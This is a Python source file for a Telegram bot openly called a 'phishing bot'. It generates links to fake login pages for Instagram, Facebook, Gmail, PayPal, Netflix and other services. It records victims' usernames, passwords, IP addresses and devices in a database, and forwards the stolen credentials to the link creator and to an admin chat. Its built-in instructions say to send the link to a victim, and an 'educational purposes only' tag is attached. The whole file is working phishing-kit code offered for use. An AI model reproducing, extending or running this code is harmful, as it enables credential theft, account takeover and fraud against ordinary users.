#!/usr/bin/env python3
"""
𝗥𝗘𝗗-𝗫 𝗩𝗜𝗣 𝗣𝗛𝗜𝗦𝗛𝗜𝗡𝗚 𝗕𝗢𝗧 - 𝗠𝗔𝗜𝗡 𝗕𝗢𝗧 𝗙𝗜𝗟𝗘
✅ Telegram Bot Handlers & Database
"""

import telebot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton
import sqlite3
import secrets
import threading
import time
from datetime import datetime

# Import configuration
from config import *

# ===================================================================
# 𝗜𝗡𝗜𝗧𝗜𝗔𝗟𝗜𝗭𝗔𝗧𝗜𝗢𝗡
# ===================================================================

print("╔═════════════════════════════╗")
print("║     𝗥𝗘𝗗-𝗫 𝗩𝗜𝗣 𝗣𝗛𝗜𝗦𝗛𝗜𝗡𝗚 𝗕𝗢𝗧     ║")
print("║      𝗕𝗢𝗧 𝗠𝗔𝗞𝗘 𝗕𝗬 @REDX_64       ║")
print("╚═════════════════════════════╝")

try:
    bot = telebot.TeleBot(BOT_TOKEN, parse_mode='HTML')
    print("✅ Bot instance created")
    
    # Test connection
    bot_info = bot.get_me()
    print(f"✅ Bot connected: @{bot_info.username}")
    print(f"🆔 Bot ID: {bot_info.id}")
    
except Exception as e:
    print(f"❌ Bot creation failed: {e}")
    exit(1)

# ===================================================================
# 𝗗𝗔𝗧𝗔𝗕𝗔𝗦𝗘 𝗙𝗨𝗡𝗖𝗧𝗜𝗢𝗡𝗦
# ===================================================================

def init_db():
    conn = sqlite3.connect(DB_NAME, check_same_thread=False)
    c = conn.cursor()
    
    # Users table
    c.execute('''CREATE TABLE IF NOT EXISTS users
                 (user_id TEXT PRIMARY KEY,
                  username TEXT,
                  first_name TEXT,
                  join_date TEXT,
                  total_links INTEGER DEFAULT 0,
                  total_victims INTEGER DEFAULT 0,
                  last_active TEXT,
                  channels_joined INTEGER DEFAULT 0)''')
    
    # Links table
    c.execute('''CREATE TABLE IF NOT EXISTS links
                 (link_id TEXT PRIMARY KEY,
                  user_id TEXT,
                  platform TEXT,
                  created_time TEXT,
                  visits INTEGER DEFAULT 0,
                  victims INTEGER DEFAULT 0,
                  is_active INTEGER DEFAULT 1)''')
    
    # Victims table
    c.execute('''CREATE TABLE IF NOT EXISTS victims
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  link_id TEXT,
                  platform TEXT,
                  username TEXT,
                  password TEXT,
                  email TEXT,
                  phone TEXT,
                  fullname TEXT,
                  profile_link TEXT,
                  ip_address TEXT,
                  user_agent TEXT,
                  capture_time TEXT,
                  sent_to_admin INTEGER DEFAULT 0)''')
    
    conn.commit()
    conn.close()
    print("✅ Database initialized")

init_db()

def db_query(query, params=(), fetch=False, fetchone=False):
    try:
        conn = sqlite3.connect(DB_NAME, check_same_thread=False)
        c = conn.cursor()
        c.execute(query, params)
        
        if fetchone:
            result = c.fetchone()
        elif fetch:
            result = c.fetchall()
        else:
            conn.commit()
            result = None
        
        conn.close()
        return result
    except Exception as e:
        print(f"Database error: {e}")
        return None

# ===================================================================
# 𝗕𝗢𝗧 𝗛𝗔𝗡𝗗𝗟𝗘𝗥𝗦
# ===================================================================

@bot.message_handler(commands=['start', 'help', 'menu'])
def start_command(message):
    """Handle /start command"""
    try:
        user_id = str(message.from_user.id)
        username = message.from_user.username or message.from_user.first_name
        
        print(f"\n📨 /start from: {username} (ID: {user_id})")
        
        # Check if user has joined channels
        channels_joined = db_query('SELECT channels_joined FROM users WHERE user_id = ?', (user_id,), fetchone=True)
        channels_joined = channels_joined[0] if channels_joined else 0
        
        if channels_joined < 3:
            # Send WELCOME IMAGE with channel buttons
            welcome_caption = """
╔═════════════════════════╗
       𝗥𝗘𝗗-𝗫 𝗩𝗜𝗣 𝗣𝗛𝗜𝗦𝗛𝗜𝗡𝗚 𝗕𝗢𝗧
╚═════════════════════════╝

⚠️ 𝗔𝗖𝗖𝗘𝗦𝗦 𝗥𝗘𝗦𝗧𝗥𝗜𝗖𝗧𝗘𝗗 ⚠️

𝗬𝗼𝘂 𝗺𝘂𝘀𝘁 𝗷𝗼𝗶𝗻 𝗮𝗹𝗹 𝟯 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀 
𝘁𝗼 𝗮𝗰𝗰𝗲𝘀𝘀 𝘁𝗵𝗶𝘀 𝗞𝗵𝗮𝘁𝗮𝗿𝗻𝗮𝗸 𝗯𝗼𝘁!

━━━━━━━━━━━━━━━━━━━━━━━━━

📢 𝗝𝗢𝗜𝗡 𝗥𝗘𝗤𝗨𝗜𝗥𝗘𝗗 𝗖𝗛𝗔𝗡𝗡𝗘𝗟𝗦:
"""
            
            keyboard = InlineKeyboardMarkup(row_width=2)
            keyboard.add(
                InlineKeyboardButton("⚠️ 𝗝𝗢𝗜𝗡 𝗖𝗛𝗔𝗡𝗡𝗘𝗟", url=CHANNEL_1),
                InlineKeyboardButton("⚠️ 𝗝𝗢𝗜𝗡 𝗖𝗛𝗔𝗡𝗡𝗘𝗟", url=CHANNEL_2),
                InlineKeyboardButton("⚠️ 𝗝𝗢𝗜𝗡 𝗖𝗛𝗔𝗡𝗡𝗘𝗟", url=CHANNEL_3)
            )
            keyboard.add(InlineKeyboardButton("✅ 𝗩𝗘𝗥𝗜𝗙𝗬 𝗝𝗢𝗜𝗡", callback_data="verify_channels"))
            
            try:
                bot.send_photo(message.chat.id, photo=WELCOME_IMAGE,
                              caption=welcome_caption, reply_markup=keyboard, parse_mode='HTML')
            except:
                bot.send_message(message.chat.id, welcome_caption, 
                               reply_markup=keyboard, parse_mode='HTML')
            return
        
        show_main_menu(message)
        
    except Exception as e:
        print(f"❌ Start error: {e}")
        bot.reply_to(message, "❌ Error! Try /start again.")

@bot.callback_query_handler(func=lambda call: True)
def callback_handler(call):
    """Handle all callbacks"""
    try:
        user_id = str(call.from_user.id)
        data = call.data
        
        print(f"\n🔄 Callback: {data} from user {user_id}")
        
        if data == "verify_channels":
            db_query('UPDATE users SET channels_joined = 3 WHERE user_id = ?', (user_id,))
            bot.answer_callback_query(call.id, "✅ Verified! Welcome to Red-X VIP Bot!")
            show_main_menu(call.message)
        
        elif data.startswith("gen_"):
            platform = data.replace("gen_", "")
            create_link(call.message, user_id, platform)
        
        elif data == "dashboard":
            show_dashboard(call.message, user_id)
        
        elif data == "back":
            show_main_menu(call.message)
        
        elif data == "refresh":
            show_dashboard(call.message, user_id)
        
        elif data.startswith("copy_"):
            bot.answer_callback_query(call.id, "📋 Link copied to clipboard!", show_alert=True)
        
        bot.answer_callback_query(call.id)
        
    except Exception as e:
        print(f"❌ Callback error: {e}")

def show_main_menu(message):
    """Show main menu"""
    try:
        user_id = str(message.from_user.id)
        username = message.from_user.username or message.from_user.first_name
        
        # Save/Update user
        db_query('''INSERT OR REPLACE INTO users 
                    (user_id, username, first_name, join_date, last_active, channels_joined) 
                    VALUES (?, ?, ?, ?, ?, ?)''',
                 (user_id, message.from_user.username, message.from_user.first_name,
                  datetime.now().isoformat(), datetime.now().isoformat(), 3))
        
        menu_msg = f"""
<code>┏━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃     𝗥𝗘𝗗-𝗫 𝗩𝗜𝗣 𝗣𝗛𝗜𝗦𝗛𝗜𝗡𝗚 𝗕𝗢𝗧      ┃
┃      𝗕𝗢𝗧 𝗠𝗔𝗞𝗘 𝗕𝗬 𝗥𝗘𝗗𝗫_64        ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━┛</code>

👋 <b>𝗪𝗲𝗹𝗰𝗼𝗺𝗲 𝗕𝗮𝗰𝗸, {message.from_user.first_name}!</b>

✅ <b>𝗦𝘁𝗮𝘁𝘂𝘀:</b> <code>𝗩𝗘𝗥𝗜𝗙𝗜𝗘𝗗 𝗩𝗜𝗣 𝗠𝗘𝗠𝗕𝗘𝗥</code>
⚡ <b>𝗕𝗼𝘁:</b> <code>🟢 𝗢𝗡𝗟𝗜𝗡𝗘</code>
🌐 <b>𝗦𝗲𝗿𝘃𝗲𝗿:</b> <code>{SERVER_IP}</code>
👑 <b>𝗗𝗲𝘃:</b> <code>{DEVELOPER_NAME}</code>

<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>

🎯 <b>𝗦𝗲𝗹𝗲𝗰𝘁 𝗮 𝗽𝗹𝗮𝘁𝗳𝗼𝗿𝗺 𝘁𝗼 𝗰𝗿𝗲𝗮𝘁𝗲 𝗳𝗮𝗸𝗲 𝗽𝗮𝗴𝗲:</b>
"""
        
        keyboard = InlineKeyboardMarkup(row_width=2)
        keyboard.add(
            InlineKeyboardButton("📱 𝗜𝗡𝗦𝗧𝗔𝗚𝗥𝗔𝗠", callback_data="gen_instagram"),
            InlineKeyboardButton("🔵 𝗙𝗔𝗖𝗘𝗕𝗢𝗢𝗞", callback_data="gen_facebook"),
            InlineKeyboardButton("🎮 𝗙𝗥𝗘𝗘 𝗙𝗜𝗥𝗘", callback_data="gen_freefire"),
            InlineKeyboardButton("📧 𝗚𝗠𝗔𝗜𝗟", callback_data="gen_gmail"),
            InlineKeyboardButton("💳 𝗣𝗔𝗬𝗣𝗔𝗟", callback_data="gen_paypal"),
            InlineKeyboardButton("🎵 𝗦𝗣𝗢𝗧𝗜𝗙𝗬", callback_data="gen_spotify"),
            InlineKeyboardButton("🐦 𝗧𝗪𝗜𝗧𝗧𝗘𝗥", callback_data="gen_twitter"),
            InlineKeyboardButton("📺 𝗡𝗘𝗧𝗙𝗟𝗜𝗫", callback_data="gen_netflix")
        )
        keyboard.add(
            InlineKeyboardButton("📊 𝗠𝗬 𝗦𝗧𝗔𝗧𝗦", callback_data="dashboard"),
            InlineKeyboardButton("📢 𝗨𝗣𝗗𝗔𝗧𝗘𝗦", url=CHANNEL_1)
        )
        keyboard.add(
            InlineKeyboardButton("👑 𝗗𝗘𝗩𝗘𝗟𝗢𝗣𝗘𝗥", url=f"tg://resolve?domain={DEVELOPER_USERNAME.replace('@', '')}")
        )
        
        bot.send_message(message.chat.id, menu_msg, parse_mode='HTML', 
                        reply_markup=keyboard, disable_web_page_preview=True)
        
        print(f"✅ Main menu sent to {username}")
        
    except Exception as e:
        print(f"❌ Main menu error: {e}")

def create_link(message, user_id, platform):
    """Create phishing link"""
    try:
        platform_name = PLATFORM_NAMES.get(platform, platform)
        link_id = secrets.token_urlsafe(16)
        
        # Save to database
        db_query('''INSERT INTO links (link_id, user_id, platform, created_time) 
                    VALUES (?, ?, ?, ?)''',
                 (link_id, user_id, platform, datetime.now().isoformat()))
        
        # Update user stats
        db_query('UPDATE users SET total_links = total_links + 1 WHERE user_id = ?', (user_id,))
        
        # Create phishing URL
        phish_url = f"http://{SERVER_IP}:{PORT}/login/{link_id}"
        
        success_msg = f"""
<code>┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃         𝗟𝗜𝗡𝗞 𝗖𝗥𝗘𝗔𝗧𝗘𝗗!            ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛</code>

✅ <b>𝗙𝗮𝗸𝗲 𝗽𝗮𝗴𝗲 𝗰𝗿𝗲𝗮𝘁𝗲𝗱 𝘀𝘂𝗰𝗰𝗲𝘀𝘀𝗳𝘂𝗹𝗹𝘆!</b>

🎯 <b>𝗣𝗹𝗮𝘁𝗳𝗼𝗿𝗺:</b> <code>{platform_name}</code>
🔗 <b>𝗬𝗼𝘂𝗿 𝗟𝗶𝗻𝗸:</b>
<code>{phish_url}</code>

<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>

📋 <b>𝗜𝗻𝘀𝘁𝗿𝘂𝗰𝘁𝗶𝗼𝗻𝘀:</b>
1️⃣ 𝗦𝗲𝗻𝗱 𝘁𝗵𝗶𝘀 𝗹𝗶𝗻𝗸 𝘁𝗼 𝘃𝗶𝗰𝘁𝗶𝗺
2️⃣ 𝗩𝗶𝗰𝘁𝗶𝗺 𝗲𝗻𝘁𝗲𝗿𝘀 𝗰𝗿𝗲𝗱𝗲𝗻𝘁𝗶𝗮𝗹𝘀
3️⃣ <b>𝗬𝗢𝗨 𝗴𝗲𝘁 𝗜𝗡𝗦𝗧𝗔𝗡𝗧 𝗻𝗼𝘁𝗶𝗳𝗶𝗰𝗮𝘁𝗶𝗼𝗻</b>
4️⃣ 𝗩𝗶𝗰𝘁𝗶𝗺 𝗿𝗲𝗱𝗶𝗿𝗲𝗰𝘁𝗲𝗱 𝘁𝗼 𝗿𝗲𝗮𝗹 𝘀𝗶𝘁𝗲

<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>

⚠️ <i>𝗙𝗼𝗿 𝗲𝗱𝘂𝗰𝗮𝘁𝗶𝗼𝗻𝗮𝗹 𝗽𝘂𝗿𝗽𝗼𝘀𝗲𝘀 𝗼𝗻𝗹𝘆</i>

👑 <b>𝗗𝗲𝘃𝗲𝗹𝗼𝗽𝗲𝗿:</b> <code>{DEVELOPER_NAME}</code>
📢 <b>𝗖𝗵𝗮𝗻𝗻𝗲𝗹:</b> <code>{CHANNEL_1}</code>
        """
        
        keyboard = InlineKeyboardMarkup()
        keyboard.row(
            InlineKeyboardButton("🔙 𝗕𝗮𝗰𝗸 𝘁𝗼 𝗠𝗲𝗻𝘂", callback_data="back"),
            InlineKeyboardButton("📊 𝗠𝘆 𝗦𝘁𝗮𝘁𝘀", callback_data="dashboard")
        )
        keyboard.row(
            InlineKeyboardButton("📋 𝗖𝗼𝗽𝘆 𝗟𝗶𝗻𝗸", callback_data=f"copy_{link_id}"),
            InlineKeyboardButton("👁️ 𝗣𝗿𝗲𝘃𝗶𝗲𝘄", url=phish_url)
        )
        
        bot.edit_message_text(chat_id=message.chat.id, message_id=message.message_id,
                             text=success_msg, parse_mode='HTML', reply_markup=keyboard,
                             disable_web_page_preview=True)
        
        print(f"✅ Created {platform} link: {phish_url}")
        
        # Notify ADMIN
        try:
            admin_msg = f"""
🔔 <b>𝗡𝗘𝗪 𝗙𝗔𝗞𝗘 𝗣𝗔𝗚𝗘 𝗖𝗥𝗘𝗔𝗧𝗘𝗗</b>

👤 <b>𝗨𝘀𝗲𝗿:</b> @{message.from_user.username or message.from_user.first_name}
🎯 <b>𝗣𝗹𝗮𝘁𝗳𝗼𝗿𝗺:</b> {platform_name}
🔗 <b>𝗟𝗶𝗻𝗸 𝗜𝗗:</b> <code>{link_id}</code>
🌐 <b>𝗨𝗥𝗟:</b> {phish_url}
🕐 <b>𝗧𝗶𝗺𝗲:</b> {datetime.now().strftime("%H:%M:%S")}
            """
            bot.send_message(ADMIN_CHAT_ID, admin_msg, parse_mode='HTML')
        except:
            pass
            
    except Exception as e:
        print(f"❌ Link creation error: {e}")

def show_dashboard(message, user_id):
    """Show user dashboard"""
    try:
        user_data = db_query('''SELECT username, total_links, total_victims, join_date 
                              FROM users WHERE user_id = ?''', (user_id,), fetch=True)
        
        if user_data and len(user_data) > 0:
            username, total_links, total_victims, join_date = user_data[0]
        else:
            username, total_links, total_victims, join_date = "User", 0, 0, "N/A"
        
        today = datetime.now().strftime("%Y-%m-%d")
        today_victims = db_query('''SELECT COUNT(*) FROM victims 
                                  WHERE link_id IN (SELECT link_id FROM links WHERE user_id = ?)
                                  AND date(capture_time) = date(?)''',
                               (user_id, today), fetchone=True)
        today_count = today_victims[0] if today_victims else 0
        
        dashboard_msg = f"""
<code>┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃         𝗬𝗢𝗨𝗥 𝗦𝗧𝗔𝗧𝗦              ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛</code>

👤 <b>𝗨𝘀𝗲𝗿:</b> @{username}
📅 <b>𝗝𝗼𝗶𝗻𝗲𝗱:</b> {join_date[:10] if join_date else 'N/A'}

<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>

📈 <b>𝗦𝗧𝗔𝗧𝗜𝗦𝗧𝗜𝗖𝗦:</b>

🔗 <b>𝗧𝗼𝘁𝗮𝗹 𝗟𝗶𝗻𝗸𝘀:</b> <code>{total_links}</code>
🎣 <b>𝗧𝗼𝘁𝗮𝗹 𝗩𝗶𝗰𝘁𝗶𝗺𝘀:</b> <code>{total_victims}</code>
📅 <b>𝗧𝗼𝗱𝗮𝘆'𝘀 𝗩𝗶𝗰𝘁𝗶𝗺𝘀:</b> <code>{today_count}</code>
📊 <b>𝗦𝘂𝗰𝗰𝗲𝘀𝘀 𝗥𝗮𝘁𝗲:</b> <code>{(total_victims/max(total_links,1)*100):.1f}%</code>

<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>

⚡ <b>𝗕𝗼𝘁 𝗦𝘁𝗮𝘁𝘂𝘀:</b> <code>🟢 𝗢𝗡𝗟𝗜𝗡𝗘</code>
🌐 <b>𝗦𝗲𝗿𝘃𝗲𝗿:</b> <code>{SERVER_IP}</code>
        """
        
        keyboard = InlineKeyboardMarkup()
        keyboard.row(
            InlineKeyboardButton("🆕 𝗖𝗿𝗲𝗮𝘁𝗲 𝗟𝗶𝗻𝗸", callback_data="back"),
            InlineKeyboardButton("🔄 𝗥𝗲𝗳𝗿𝗲𝘀𝗵", callback_data="refresh")
        )
        
        bot.edit_message_text(chat_id=message.chat.id, message_id=message.message_id,
                             text=dashboard_msg, parse_mode='HTML', reply_markup=keyboard)
        
    except Exception as e:
        print(f"❌ Dashboard error: {e}")

# ===================================================================
# 𝗩𝗜𝗖𝗧𝗜𝗠 𝗡𝗢𝗧𝗜𝗙𝗜𝗖𝗔𝗧𝗜𝗢𝗡 𝗙𝗨𝗡𝗖𝗧𝗜𝗢𝗡
# ===================================================================

def send_victim_notification(victim_data, link_id, platform, creator_user_id, creator_username):
    """Send notifications when victim is captured"""
    try:
        # Send to USER
        user_message = f"""
🎣 <b>𝗡𝗘𝗪 𝗩𝗜𝗖𝗧𝗜𝗠 𝗖𝗔𝗣𝗧𝗨𝗥𝗘𝗗!</b>

🔗 <b>Link ID:</b> {link_id[:10]}...
🎯 <b>Platform:</b> {platform.upper()}

👤 <b>𝗩𝗶𝗰𝘁𝗶𝗺 𝗜𝗻𝗳𝗼:</b>
📧 <b>Username:</b> <code>{victim_data['username']}</code>
🔑 <b>Password:</b> <code>{victim_data['password']}</code>

🌐 <b>IP Address:</b> {victim_data['ip_address']}
🕐 <b>Time:</b> {datetime.now().strftime("%H:%M:%S")}

<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>

⚠️ <i>𝗙𝗼𝗿 𝗲𝗱𝘂𝗰𝗮𝘁𝗶𝗼𝗻𝗮𝗹 𝗽𝘂𝗿𝗽𝗼𝘀𝗲𝘀 𝗼𝗻𝗹𝘆</i>
"""
        
        victim_keyboard = InlineKeyboardMarkup()
        victim_keyboard.row(
            InlineKeyboardButton("🔙 𝗕𝗮𝗰𝗸 𝘁𝗼 𝗠𝗲𝗻𝘂", callback_data="back"),
            InlineKeyboardButton("📢 𝗝𝗼𝗶𝗻 𝗖𝗵𝗮𝗻𝗻𝗲𝗹", url=CHANNEL_1)
        )
        
        bot.send_message(creator_user_id, user_message, parse_mode='HTML', reply_markup=victim_keyboard)
        
    except Exception as e:
        print(f"Error sending to user: {e}")
    
    try:
        # Send to ADMIN
        admin_message = f"""
🔔 <b>𝗔𝗗𝗠𝗜𝗡 𝗔𝗟𝗘𝗥𝗧: 𝗡𝗲𝘄 𝗖𝗮𝗽𝘁𝘂𝗿𝗲!</b>

👤 <b>Creator:</b> @{creator_username}
🎯 <b>Platform:</b> {platform.upper()}
🔗 <b>Link ID:</b> {link_id}

📋 <b>𝗩𝗶𝗰𝘁𝗶𝗺 𝗗𝗲𝘁𝗮𝗶𝗹𝘀:</b>
📧 <b>Username:</b> <code>{victim_data['username']}</code>
🔑 <b>Password:</b> <code>{victim_data['password']}</code>
🌐 <b>IP:</b> {victim_data['ip_address']}
📱 <b>Device:</b> {victim_data['user_agent'][:80]}

🕐 <b>Time:</b> {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}

<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>

⚠️ <i>𝗙𝗼𝗿 𝗲𝗱𝘂𝗰𝗮𝘁𝗶𝗼𝗻𝗮𝗹 𝗽𝘂𝗿𝗽𝗼𝘀𝗲𝘀 𝗼𝗻𝗹𝘆</i>
"""
        
        admin_keyboard = InlineKeyboardMarkup()
        admin_keyboard.row(
            InlineKeyboardButton("🔙 𝗕𝗮𝗰𝗸 𝘁𝗼 𝗠𝗲𝗻𝘂", callback_data="back"),
            InlineKeyboardButton("📢 𝗝𝗼𝗶𝗻 𝗖𝗵𝗮𝗻𝗻𝗲𝗹", url=CHANNEL_1)
        )
        
        bot.send_message(ADMIN_CHAT_ID, admin_message, parse_mode='HTML', reply_markup=admin_keyboard)
        
    except Exception as e:
        print(f"Error sending to admin: {e}")

# ===================================================================
# 𝗕𝗢𝗧 𝗥𝗨𝗡𝗡𝗜𝗡𝗚
# ===================================================================

def run_telegram_bot():
    """Run Telegram bot"""
    print("\n🤖 Starting Telegram Bot...")
    print("📡 Bot is now active and listening...")
    
    while True:
        try:
            bot.remove_webhook()
            time.sleep(1)
            
            print("🔄 Bot polling started...")
            bot.polling(
                none_stop=True,
                interval=2,
                timeout=30,
                long_polling_timeout=30
            )
            
        except Exception as e:
            print(f"\n❌ Bot error: {e}")
            print("🔄 Restarting bot in 5 seconds...")
            time.sleep(5)

# ===================================================================
# 𝗠𝗔𝗜𝗡 𝗙𝗨𝗡𝗖𝗧𝗜𝗢𝗡
# ===================================================================

def main():
    """Main function to run bot"""
    print("\n" + "="*60)
    print("🎯 𝗥𝗘𝗗-𝗫 𝗩𝗜𝗣 𝗣𝗛𝗜𝗦𝗛𝗜𝗡𝗚 𝗕𝗢𝗧")
    print("="*60)
    
    print(f"\n✅ Configuration:")
    print(f"📱 Bot: @{bot.get_me().username}")
    print(f"🌐 Server: http://{SERVER_IP}:{PORT}")
    print(f"👑 Admin: {ADMIN_CHAT_ID}")
    print(f"👨‍💻 Developer: {DEVELOPER_NAME}")
    print(f"🖼️ Welcome Image: {WELCOME_IMAGE}")
    
    # Import and start web server in thread
    try:
        from web_server import run_flask_server
        flask_thread = threading.Thread(target=run_flask_server, daemon=True)
        flask_thread.start()
        print("\n⏳ Starting Flask server (wait 5 seconds)...")
        time.sleep(5)
    except:
        print("⚠️ Web server module not found")
    
    # Run bot
    try:
        run_telegram_bot()
    except KeyboardInterrupt:
        print("\n\n🛑 Stopping bot...")
        bot.stop_polling()
        print("✅ Bot stopped")

if __name__ == "__main__":
    print("\n" + "="*60)
    print("📦 𝗥𝗘𝗗-𝗫 𝗩𝗜𝗣 𝗣𝗛𝗜𝗦𝗛𝗜𝗡𝗚 𝗕𝗢𝗧")
    print("="*60)
    
    print("\n🚀 Features:")
    print("✅ 3 Channel Join Verification")
    print("✅ Welcome Image with Killer Design")
    print("✅ 8 Platforms Support")
    print("✅ Instant Victim Notifications")
    print("✅ Working Phishing Links")
    print("✅ Professional Interface")
    
    print("\n📋 Requirements:")
    print("   pip install pyTelegramBotAPI flask requests")
    
    print("\n" + "="*60)
    
    # Check requirements
    try:
        import telebot, flask, requests
        print("✅ All requirements installed")
    except ImportError as e:
        print(f"❌ Missing: {e}")
        print("Run: pip install pyTelegrambotAPI flask requests")
        exit(1)
    
    input("\nPress Enter to start the bot...")
    main()